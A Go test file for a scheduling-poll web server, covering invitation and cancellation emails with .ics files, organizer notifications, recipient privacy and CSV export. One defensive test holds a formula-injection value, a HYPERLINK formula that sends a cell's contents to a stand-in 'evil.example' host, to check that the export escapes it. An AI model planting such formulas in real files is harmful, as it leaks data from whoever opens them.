package server

import (
	"encoding/csv"
	"net/http"
	"net/url"
	"strings"
	"testing"

	"github.com/lporcheron/quorum/internal/mail"
)

func TestFinalizeSendsInvitations(t *testing.T) {
	ts, mailer := newTestServer(t)

	// The organizer has an account so notifications have a recipient.
	organizer := jarClient(t)
	signInByEmail(t, ts, mailer, organizer, "organizer@example.com")
	resp, _ := cPost(t, organizer, ts.URL+"/polls", url.Values{
		"title":            {"Team dinner"},
		"kind":             {"timed"},
		"timezone":         {"Europe/Paris"},
		"option_date":      {"2026-09-12"},
		"option_start":     {"19:00"},
		"option_duration":  {"120"},
		"notify_organizer": {"1"},
	})
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("create: %d", resp.StatusCode)
	}
	managePath := resp.Request.URL.Path
	public := strings.TrimSuffix(managePath, "/manage")

	// Two guests vote, one with an email.
	_, pageBody := cGet(t, jarClient(t), ts.URL+public)
	ids := optionIDs(t, pageBody)
	anon := jarClient(t)
	cPost(t, anon, ts.URL+public+"/participants", url.Values{
		"name": {"Bob"}, "email": {"bob@example.com"}, "vote_" + ids[0]: {"yes"},
	})
	cPost(t, anon, ts.URL+public+"/participants", url.Values{
		"name": {"NoMail"}, "vote_" + ids[0]: {"ifneedbe"},
	})
	cPost(t, jarClient(t), ts.URL+public+"/participants", url.Values{
		"name": {"Carol"}, "email": {"carol@example.com"}, "vote_" + ids[0]: {"no"},
	})

	// The organizer got a "new vote" notification for each.
	mailer.waitFor(t, func(msgs []mail.Message) bool {
		n := 0
		for _, m := range msgs {
			if m.To == "organizer@example.com" && strings.Contains(m.Subject, "Team dinner") {
				n++
			}
		}
		return n >= 3
	})

	// Finalize on the first option.
	var body string
	resp, body = cPostS(t, ts, organizer, managePath+"/finalize", url.Values{"option_id": {ids[0]}})
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("finalize: %d", resp.StatusCode)
	}
	if !strings.Contains(body, "19:00") {
		t.Errorf("manage page missing the finalized banner")
	}

	// Everyone with an email gets the invitation with the .ics attached.
	msgs := mailer.waitFor(t, func(msgs []mail.Message) bool {
		got := map[string]bool{}
		for _, m := range msgs {
			if len(m.Attachments) == 1 && m.Attachments[0].Filename == "invite.ics" {
				got[m.To] = true
			}
		}
		return got["bob@example.com"] && got["organizer@example.com"]
	})
	var invite mail.Message
	for _, m := range msgs {
		if m.To == "bob@example.com" && len(m.Attachments) == 1 {
			invite = m
		}
	}
	icsBody := string(invite.Attachments[0].Content)
	for _, want := range []string{"METHOD:REQUEST", "DTSTART:20260912T170000Z", "SUMMARY:Team dinner", "mailto:bob@example.com"} {
		if !strings.Contains(icsBody, want) {
			t.Errorf("invite.ics missing %q:\n%s", want, icsBody)
		}
	}
	// Each copy names its own recipient only: other voters' addresses
	// never travel to Bob.
	for _, leak := range []string{"carol@example.com", "organizer@example.com"} {
		if strings.Contains(icsBody, leak) {
			t.Errorf("Bob's invite.ics leaks %s:\n%s", leak, icsBody)
		}
	}
	if !strings.Contains(invite.Attachments[0].ContentType, "method=REQUEST") {
		t.Errorf("attachment content type = %q", invite.Attachments[0].ContentType)
	}

	// Voting is closed; the public page shows the decision and the .ics
	// link.
	resp, _ = cPost(t, jarClient(t), ts.URL+public+"/participants", url.Values{"name": {"Late"}})
	if resp.StatusCode != http.StatusConflict {
		t.Errorf("vote after finalize: %d, want 409", resp.StatusCode)
	}
	_, body = cGet(t, jarClient(t), ts.URL+public)
	if !strings.Contains(body, "calendar.ics") {
		t.Errorf("public page missing the calendar link")
	}

	// The feed serves the confirmed event only.
	resp, feed := cGet(t, jarClient(t), ts.URL+public+"/calendar.ics")
	if resp.StatusCode != http.StatusOK || resp.Header.Get("Content-Type") != "text/calendar; charset=utf-8" {
		t.Fatalf("feed: %d %s", resp.StatusCode, resp.Header.Get("Content-Type"))
	}
	if strings.Count(feed, "BEGIN:VEVENT") != 1 || !strings.Contains(feed, "STATUS:CONFIRMED") {
		t.Errorf("feed content wrong:\n%s", feed)
	}

	// Cancel: everyone gets the CANCEL object.
	resp, _ = cPostS(t, ts, organizer, managePath+"/cancel", nil)
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("cancel: %d", resp.StatusCode)
	}
	mailer.waitFor(t, func(msgs []mail.Message) bool {
		for _, m := range msgs {
			if m.To == "bob@example.com" && len(m.Attachments) == 1 && m.Attachments[0].Filename == "cancel.ics" {
				return strings.Contains(string(m.Attachments[0].Content), "METHOD:CANCEL")
			}
		}
		return false
	})
	_, feed = cGet(t, jarClient(t), ts.URL+public+"/calendar.ics")
	if !strings.Contains(feed, "STATUS:CANCELLED") {
		t.Errorf("feed after cancel:\n%s", feed)
	}
	_, body = cGet(t, jarClient(t), ts.URL+public)
	if !strings.Contains(body, "annul") && !strings.Contains(body, "cancel") {
		t.Errorf("public page missing the cancelled notice")
	}
}

func TestCommentNotifiesOrganizer(t *testing.T) {
	ts, mailer := newTestServer(t)
	organizer := jarClient(t)
	signInByEmail(t, ts, mailer, organizer, "org2@example.com")
	resp, _ := cPost(t, organizer, ts.URL+"/polls", url.Values{
		"title": {"Picnic"}, "kind": {"allday"}, "option_date": {"2026-08-15"},
		"allow_comments": {"1"}, "notify_organizer": {"1"},
	})
	public := strings.TrimSuffix(resp.Request.URL.Path, "/manage")

	cPost(t, jarClient(t), ts.URL+public+"/comments", url.Values{
		"author_name": {"Carol"}, "body": {"Bring games!"},
	})
	mailer.waitFor(t, func(msgs []mail.Message) bool {
		for _, m := range msgs {
			if m.To == "org2@example.com" && strings.Contains(m.Subject, "Picnic") && strings.Contains(m.Text, "Carol") {
				return true
			}
		}
		return false
	})
}

func TestGuestPollSendsNoNotifications(t *testing.T) {
	ts, mailer := newTestServer(t)
	adminPath := createPoll(t, ts, nil) // anonymous creator
	public := pollPath(adminPath)

	_, body := get(t, ts, public, nil)
	ids := optionIDs(t, body)
	cPost(t, jarClient(t), ts.URL+public+"/participants", url.Values{
		"name": {"Silent"}, "vote_" + ids[0]: {"yes"},
	})
	// Nothing should ever arrive: without an organizer account the
	// notification is skipped at enqueue time, synchronously.
	mailer.mu.Lock()
	n := len(mailer.msgs)
	mailer.mu.Unlock()
	if n != 0 {
		t.Errorf("guest poll produced %d notifications", n)
	}
}

func TestCSVExport(t *testing.T) {
	ts, _ := newTestServer(t)
	adminPath := createPoll(t, ts, nil)
	public := pollPath(adminPath)
	_, body := get(t, ts, public, nil)
	ids := optionIDs(t, body)
	cPost(t, jarClient(t), ts.URL+public+"/participants", url.Values{
		"name": {"Ada"}, "email": {"ada@example.com"},
		"vote_" + ids[0]: {"yes"}, "vote_" + ids[1]: {"no"},
	})

	resp, csvBody := get(t, ts, adminPath+"/export.csv", nil)
	if resp.StatusCode != http.StatusOK || !strings.Contains(resp.Header.Get("Content-Type"), "text/csv") {
		t.Fatalf("export: %d %s", resp.StatusCode, resp.Header.Get("Content-Type"))
	}
	for _, want := range []string{"Ada", "ada@example.com", "Yes", "No", "19:00 – 21:00 (Europe/Paris)", "Totals (yes / if need be / no)"} {
		if !strings.Contains(csvBody, want) {
			t.Errorf("csv missing %q:\n%s", want, csvBody)
		}
	}
	// The export is organizer-only: an anonymous /manage request is
	// sent to the login page instead of the file.
	resp, _ = get(t, ts, public+"/manage/export.csv", nil)
	if resp.Request.URL.Path != "/login" || strings.Contains(resp.Header.Get("Content-Type"), "text/csv") {
		t.Errorf("csv served without authorization (landed on %s)", resp.Request.URL.Path)
	}
}

// TestCSVExportNeutralizesFormulas covers the one direction in which a
// voter can reach the organizer's machine: the name they type is
// written into a file the organizer opens in a spreadsheet.
func TestCSVExportNeutralizesFormulas(t *testing.T) {
	ts, _ := newTestServer(t)
	adminPath := createPoll(t, ts, nil)
	public := pollPath(adminPath)
	_, body := get(t, ts, public, nil)
	ids := optionIDs(t, body)

	hostile := `=HYPERLINK("http://evil.example/"&A1,"Click")`
	cPost(t, jarClient(t), ts.URL+public+"/participants", url.Values{
		"name": {hostile}, "email": {"+1234@example.com"},
		"vote_" + ids[0]: {"yes"},
	})

	resp, csvBody := get(t, ts, adminPath+"/export.csv", nil)
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("export: %d", resp.StatusCode)
	}
	// No cell starts on a sigil the spreadsheet would evaluate, and the
	// text still survives behind the escape — the organizer has to be
	// able to read the name they were given.
	recs := parseCSV(t, csvBody)
	for _, rec := range recs {
		for _, cell := range rec {
			if cell != "" && strings.IndexByte("=+-@\t\r", cell[0]) >= 0 {
				t.Errorf("cell %q would be evaluated as a formula", cell)
			}
		}
	}
	if got := recs[1][0]; got != "'"+hostile {
		t.Errorf("name cell = %q, want the escaped original", got)
	}
	if got := recs[1][1]; got != "'+1234@example.com" {
		t.Errorf("email cell = %q, want the escaped original", got)
	}
}

func parseCSV(t *testing.T, body string) [][]string {
	t.Helper()
	recs, err := csv.NewReader(strings.NewReader(body)).ReadAll()
	if err != nil {
		t.Fatalf("the export is not valid CSV: %v", err)
	}
	return recs
}

// TestReopenWithdrawsTheDate: undoing a decision puts the poll back to
// voting and sends everyone who got the invitation a cancellation for
// the withdrawn date.
func TestReopenWithdrawsTheDate(t *testing.T) {
	ts, mailer := newTestServer(t)
	organizer := jarClient(t)
	signInByEmail(t, ts, mailer, organizer, "organizer@example.com")
	resp, _ := cPost(t, organizer, ts.URL+"/polls", url.Values{
		"title":           {"Retro"},
		"kind":            {"timed"},
		"timezone":        {"Europe/Paris"},
		"option_date":     {"2026-09-12", "2026-09-13"},
		"option_start":    {"19:00", "19:00"},
		"option_duration": {"60", "60"},
	})
	managePath := resp.Request.URL.Path
	public := strings.TrimSuffix(managePath, "/manage")
	_, pageBody := cGet(t, jarClient(t), ts.URL+public)
	ids := optionIDs(t, pageBody)
	cPost(t, jarClient(t), ts.URL+public+"/participants", url.Values{
		"name": {"Bob"}, "email": {"bob@example.com"}, "vote_" + ids[0]: {"yes"},
	})

	cPostS(t, ts, organizer, managePath+"/finalize", url.Values{"option_id": {ids[0]}})
	resp, body := cPostS(t, ts, organizer, managePath+"/reopen", nil)
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("reopen: %d", resp.StatusCode)
	}
	if strings.Contains(body, "Final date") {
		t.Errorf("manage page still shows a final date after reopening")
	}
	mailer.waitFor(t, func(msgs []mail.Message) bool {
		for _, m := range msgs {
			// Decided (revision 1), then reopened: the withdrawal is
			// revision 2, above the invitation calendars hold.
			if m.To == "bob@example.com" && strings.Contains(m.Subject, "date withdrawn") &&
				len(m.Attachments) == 1 && strings.Contains(string(m.Attachments[0].Content), "METHOD:CANCEL") &&
				strings.Contains(string(m.Attachments[0].Content), "SEQUENCE:2") {
				return true
			}
		}
		return false
	})

	// Voting is open again, and a new decision can be made.
	resp, _ = cPost(t, jarClient(t), ts.URL+public+"/participants", url.Values{"name": {"Late"}, "vote_" + ids[1]: {"yes"}})
	if resp.StatusCode != http.StatusOK {
		t.Errorf("vote after reopen: %d, want 200", resp.StatusCode)
	}
	if resp, _ = cPostS(t, ts, organizer, managePath+"/finalize", url.Values{"option_id": {ids[1]}}); resp.StatusCode != http.StatusOK {
		t.Errorf("finalize again: %d", resp.StatusCode)
	}
	mailer.waitFor(t, func(msgs []mail.Message) bool {
		for _, m := range msgs {
			if m.To == "bob@example.com" && len(m.Attachments) == 1 && m.Attachments[0].Filename == "invite.ics" &&
				strings.Contains(string(m.Attachments[0].Content), "SEQUENCE:3") {
				return true
			}
		}
		return false
	})

	// A live poll has no decision to undo.
	resp, _ = cPostS(t, ts, organizer, managePath+"/reopen", nil)
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("reopen finalized again: %d", resp.StatusCode)
	}
	if resp, _ = cPostS(t, ts, organizer, managePath+"/reopen", nil); resp.StatusCode != http.StatusConflict {
		t.Errorf("reopen a live poll: %d, want 409", resp.StatusCode)
	}
}
